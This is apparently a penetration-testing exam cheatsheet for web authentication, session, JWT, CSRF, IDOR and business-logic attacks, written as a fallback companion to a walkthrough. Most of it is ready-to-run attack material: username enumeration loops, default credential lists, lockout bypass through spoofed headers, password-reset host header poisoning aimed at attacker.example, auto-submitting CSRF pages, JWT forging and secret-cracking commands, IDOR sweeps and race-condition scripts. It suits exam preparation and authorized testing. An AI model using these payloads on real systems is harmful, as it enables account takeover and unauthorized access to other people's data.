# 📜 Phase 5 Cheatsheet: Fallbacks and Variants

**Primary playbook:** [🧭 phase-walkthrough.md](<./🧭 phase-walkthrough.md>). Use this file when a walkthrough payload fails, you need a longer per-technique list, a CSRF/JWT tool reference, or a manual curl fallback. Section names match the walkthrough's block letters.

Placeholders follow the walkthrough: `<URL>`, `<USER_A>`/`<USER_B>`, `<ADMIN>`, `<SESSIONID>`/`<COOKIE>`, `<JWT>`, `<ID>`/`<OBJID>`, `<PARAM>`, `<TOKEN>`, `<REQ_FILE>`, `<SCHEME>`/`<VHOST>`/`<PORT>`, `<PROXY>`. Kali has no internet on exam day — `jwt_tool`, `hashcat` and their bundled wordlists are what you have; nothing here needs an external service.

---

## Table of contents

- [Account enumeration variants (B)](#account-enumeration-variants-b)
- [Default credential bank (C)](#default-credential-bank-c)
- [Lockout and brute-force discipline (C)](#lockout-and-brute-force-discipline-c)
- [Auth bypass tamper bank (D)](#auth-bypass-tamper-bank-d)
- [Password reset attack bank (E)](#password-reset-attack-bank-e)
- [MFA bypass bank (F)](#mfa-bypass-bank-f)
- [Cookie and HSTS inspection (G)](#cookie-and-hsts-inspection-g)
- [Session fixation / timeout / logout tests (H)](#session-fixation--timeout--logout-tests-h)
- [CSRF PoC templates (M)](#csrf-poc-templates-m)
- [JWT attack bank (J)](#jwt-attack-bank-j)
- [IDOR / privilege escalation sweep (K)](#idor--privilege-escalation-sweep-k)
- [Business logic tamper bank (L)](#business-logic-tamper-bank-l)
- [Tool fallbacks](#tool-fallbacks)
- [Reading output](#reading-output)

---

## Account enumeration variants (B)

```bash
# Login oracle
curl -sk -o /tmp/valid.html -w "%{http_code} %{size_download} %{time_total}\n" -X POST "<SCHEME>://<VHOST>/login" --data "user=<KNOWN_VALID>&pass=wrongpass123"
curl -sk -o /tmp/invalid.html -w "%{http_code} %{size_download} %{time_total}\n" -X POST "<SCHEME>://<VHOST>/login" --data "user=definitely-not-a-user&pass=wrongpass123"
diff /tmp/valid.html /tmp/invalid.html

# Registration oracle ("username taken" vs. generic)
curl -sk -X POST "<SCHEME>://<VHOST>/register" --data "username=<KNOWN_VALID>&email=test@test.com&password=Test123!"

# Forgot-password oracle
curl -sk -X POST "<SCHEME>://<VHOST>/forgot-password" --data "email=<KNOWN_VALID_EMAIL>"
curl -sk -X POST "<SCHEME>://<VHOST>/forgot-password" --data "email=not-a-real-user@test.com"

# Bulk username sweep against a wordlist (bounded — stop once the oracle is confirmed)
while read u; do
  curl -sk -o /dev/null -w "$u: %{size_download} %{time_total}\n" -X POST "<SCHEME>://<VHOST>/login" --data "user=$u&pass=wrongpass123"
done < /usr/share/seclists/Usernames/top-usernames-shortlist.txt
```

**Role-tamper variants at registration:**

```text
role=admin           isAdmin=true           user_type=administrator
privilege=1          account_level=99       is_staff=true
```

---

## Default credential bank (C)

```text
admin:admin            admin:password         admin:<blank>
admin:admin123         administrator:admin    administrator:password
root:root              root:toor              test:test
guest:guest            demo:demo              user:user
```

Always cross-reference the CMS/platform fingerprinted in Phase 1/7 — `searchsploit <product> default credentials` or the product's own documentation beats a generic list.

---

## Lockout and brute-force discipline (C)

```text
# Bounded Intruder-style sweep via curl — stop at 10 attempts, not hundreds
for i in $(seq 1 10); do
  curl -sk -o /dev/null -w "attempt $i: %{http_code}\n" -X POST "<SCHEME>://<VHOST>/login" \
    -H "X-Forwarded-For: 10.10.10.$i" --data "user=<USER_A>&pass=wrong$i"
done
```

Vary one header at a time (`X-Forwarded-For`, `X-Real-IP`, `User-Agent`) across repeats to test whether lockout keys on a spoofable value. Never run an unbounded brute force against a shared exam target — the point is to confirm the *mechanism*, not to actually crack a password this way.

---

## Auth bypass tamper bank (D)

```text
# Forced browsing — try every Phase 1 inventoried admin/protected path cold
GET /admin
GET /dashboard
GET /account/settings
GET /api/admin/users

# Cookie/flag tamper
Cookie: authenticated=false  →  authenticated=true
Cookie: logged_in=0          →  logged_in=1
Cookie: role=user            →  role=admin

# Response tamper (intercept the login response before the client reads it)
{"success":false}                    → {"success":true}
{"status":"mfa_required"}            → {"status":"ok"}
{"authenticated":false,"role":null}  → {"authenticated":true,"role":"admin"}

# Verb tampering on an auth-gated action
X-HTTP-Method-Override: GET
X-HTTP-Method-Override: PUT
_method=GET   (in a POST body, framework-dependent)
```

---

## Password reset attack bank (E)

```text
# Host header poisoning
POST /forgot-password HTTP/1.1
Host: attacker.example
X-Forwarded-Host: attacker.example

email=<USER_A_EMAIL>

# Token predictability — request several, diff for a pattern
for i in 1 2 3; do curl -sk -X POST "<SCHEME>://<VHOST>/forgot-password" --data "email=<USER_A_EMAIL>"; sleep 1; done

# Token reuse after consumption
curl -sk "<SCHEME>://<VHOST>/reset-password?token=<ALREADY_USED_TOKEN>&new_password=Pwned123!"

# IDOR on the reset step itself (token not bound to the requesting account)
curl -sk "<SCHEME>://<VHOST>/reset-password?token=<USER_A_TOKEN>&user_id=<USER_B_ID>&new_password=Pwned123!"

# Remember-me cookie decode
echo "<REMEMBER_COOKIE>" | base64 -d
echo "<REMEMBER_COOKIE>" | base64 -d | xxd   # if not printable, inspect raw bytes

# Post-logout cache check
curl -sk -I "<SCHEME>://<VHOST>/account" -b "<COOKIE>" | grep -i "cache-control\|pragma"
```

---

## MFA bypass bank (F)

```text
# Direct post-MFA navigation
GET /dashboard                 (after only step 1 completes)

# Response flag flip
{"mfa_required":true}  →  {"mfa_required":false}
{"step":"mfa"}         →  {"step":"complete"}

# Trusted-device cookie replay across sessions
Cookie: trusted_device=<CAPTURED_VALUE>

# Bounded OTP sweep (small keyspace, confirm, don't exhaust)
for code in 000000 111111 123456 000001 000002; do
  curl -sk -o /dev/null -w "$code: %{http_code}\n" -X POST "<SCHEME>://<VHOST>/mfa/verify" --data "code=$code"
done
```

---

## Cookie and HSTS inspection (G)

```bash
curl -sk -I "<SCHEME>://<VHOST>/login" -c - -b "" | grep -i "set-cookie"
curl -sk -I "<SCHEME>://<VHOST>/" | grep -i "strict-transport-security"
curl -sk -I "http://<VHOST>/" -w "%{redirect_url}\n" -o /dev/null   # confirm HTTP→HTTPS redirect exists
```

| Cookie attribute | Example of a secure line |
|---|---|
| `Secure` | `Set-Cookie: SESSIONID=...; Secure; HttpOnly; SameSite=Strict` |
| `HttpOnly` | same |
| `SameSite` | `Strict` blocks nearly all cross-site sends; `Lax` still allows top-level GET navigation |
| Expiry | A session cookie with no `Expires`/`Max-Age` dies with the browser — persistent long-lived cookies need `Secure`+`HttpOnly` even more |

---

## Session fixation / timeout / logout tests (H)

```text
# Fixation — if the app accepts an externally supplied session ID
GET /login?PHPSESSID=<ATTACKER_CHOSEN>
GET /;jsessionid=<ATTACKER_CHOSEN>
```

```bash
# Logout invalidation check
curl -sk -b "SESSIONID=<CAPTURED_BEFORE_LOGOUT>" "<SCHEME>://<VHOST>/account"

# Timeout check — wait past the stated window, then replay
sleep <TIMEOUT_SECONDS>
curl -sk -b "SESSIONID=<CAPTURED>" "<SCHEME>://<VHOST>/account"
```

A `200` with real authenticated content on either replay is the finding.

---

## CSRF PoC templates (M)

**GET-based (state change via query string):**

```html
<img src="<SCHEME>://<VHOST>/account/delete?confirm=yes" width="0" height="0">
```

**POST-based auto-submit form:**

```html
<html>
  <body onload="document.forms[0].submit()">
    <form action="<SCHEME>://<VHOST>/account/email/change" method="POST">
      <input type="hidden" name="email" value="attacker@evil.example">
    </form>
  </body>
</html>
```

**JSON body (needs `fetch`, since forms can't send `application/json`):**

```html
<script>
fetch("<SCHEME>://<VHOST>/api/account/email", {
  method: "POST",
  credentials: "include",
  headers: {"Content-Type":"text/plain"},
  body: JSON.stringify({email:"attacker@evil.example"})
});
</script>
```

Burp's "Generate CSRF PoC" (right-click a request) does the same for a captured request and is faster than hand-building the form when the request is already in Repeater.

---

## JWT attack bank (J)

```bash
# Decode without verifying
echo "<HEADER_B64>" | base64 -d 2>/dev/null; echo
echo "<PAYLOAD_B64>" | base64 -d 2>/dev/null; echo

# alg:none
jwt_tool <JWT> -X a

# Weak HMAC secret cracking (HS256)
jwt_tool <JWT> -C -d /usr/share/wordlists/rockyou.txt
hashcat -a 0 -m 16500 <JWT_FILE> /usr/share/wordlists/rockyou.txt

# RS256 → HS256 key confusion (needs the server's public key, PEM format)
jwt_tool <JWT> -X k -pk public.pem

# kid header injection (path traversal / SQLi into key lookup, if the server reads kid from disk/DB)
jwt_tool <JWT> -T   # interactive tamper mode, lets you edit kid and re-sign

# Claim tampering once a secret is known/cracked
jwt_tool <JWT> -S hs256 -p "<CRACKED_SECRET>" -I -pc role -pv admin
```

| Attack | Needs | Confirms by |
|---|---|---|
| `alg:none` | Server never checks `alg` is non-`none` | Forged token accepted at a protected endpoint |
| HS256 secret crack | Server uses a weak/common HMAC secret | A wordlist hit re-signs successfully |
| RS256→HS256 confusion | Server's RSA public key is retrievable, and it accepts both algorithms | Re-signed HS256 token (keyed on the public key) is accepted |
| `kid` injection | Server resolves `kid` to a file/DB value used as the signing key | A known/controllable `kid` value lets you pick a known key |
| Expired/replayed token | Server does not re-check `exp`/`nbf` server-side | Token accepted after its stated expiry |

---

## IDOR / privilege escalation sweep (K)

```bash
# ID sweep across a range, authenticated as USER_A
for id in $(seq 1030 1050); do
  curl -sk -o /dev/null -w "$id: %{http_code} %{size_download}\n" -b "<COOKIE_A>" "<SCHEME>://<VHOST>/api/orders/$id"
done

# Same endpoint, older API version / different verb
curl -sk -b "<COOKIE_LOW_PRIV>" "<SCHEME>://<VHOST>/api/v1/admin/report"
curl -sk -b "<COOKIE_LOW_PRIV>" -X GET "<SCHEME>://<VHOST>/api/v2/admin/report"

# Parameter pollution
curl -sk -b "<COOKIE_A>" "<SCHEME>://<VHOST>/account?user_id=<ID_A>&user_id=<ID_B>"

# Direct role-change replay
curl -sk -b "<COOKIE_LOW_PRIV>" -X POST "<SCHEME>://<VHOST>/api/users/<MY_OWN_ID>/role" --data '{"role":"admin"}' -H "Content-Type: application/json"
```

GUID/encoded IDs are not immune — check whether the ID is base64/hex of a sequential integer, or leaks elsewhere (an API response, a different endpoint) before concluding IDOR does not apply.

---

## Business logic tamper bank (L)

```json
// Price/quantity tamper
{"item":"sku123","quantity":1,"price":99.99}   →   {"item":"sku123","quantity":-1,"price":0.01}

// Coupon/discount reuse
{"coupon":"SAVE20"}   // resend after first redemption

// Workflow step skip — request the final step's endpoint with a fabricated prior-step token/id
POST /checkout/confirm   {"cart_id":"<ID>","payment_verified":true}
```

```bash
# Race condition — fire the same one-time action in parallel (Burp Repeater: select requests → "Send group in parallel")
for i in 1 2 3 4 5; do curl -sk -b "<COOKIE_A>" -X POST "<SCHEME>://<VHOST>/coupon/redeem" --data "code=SAVE20" & done; wait
```

---

## Tool fallbacks

| Tool | If missing/fails | Fallback |
|---|---|---|
| `jwt_tool` | Not preinstalled | Manual `base64 -d` decode + a Python one-liner with `hmac`/`PyJWT` to re-sign |
| `hashcat` | GPU unavailable, slow | `john --format=HMAC-SHA256` against the same wordlist, smaller scope |
| Burp Intruder | Community rate limit | Sequential `curl`/`for` loop, same bounded attempt count |
| Burp "Generate CSRF PoC" | Not available/Community quirk | Hand-build the HTML template above from the captured request |

## Reading output

- **A `200` is not proof by itself** — confirm the response body actually contains the other account's/role's real data, not a generic page.
- **Timing differences need repetition** — one slow login is noise; three consistent repeats across valid/invalid usernames is signal.
- **A decoded JWT payload is informational until re-signed and accepted** — decoding proves nothing about forgeability on its own.
- **A tampered business-logic value only counts if the final response/total reflects it** — an accepted request with a server-recalculated total is not a finding.
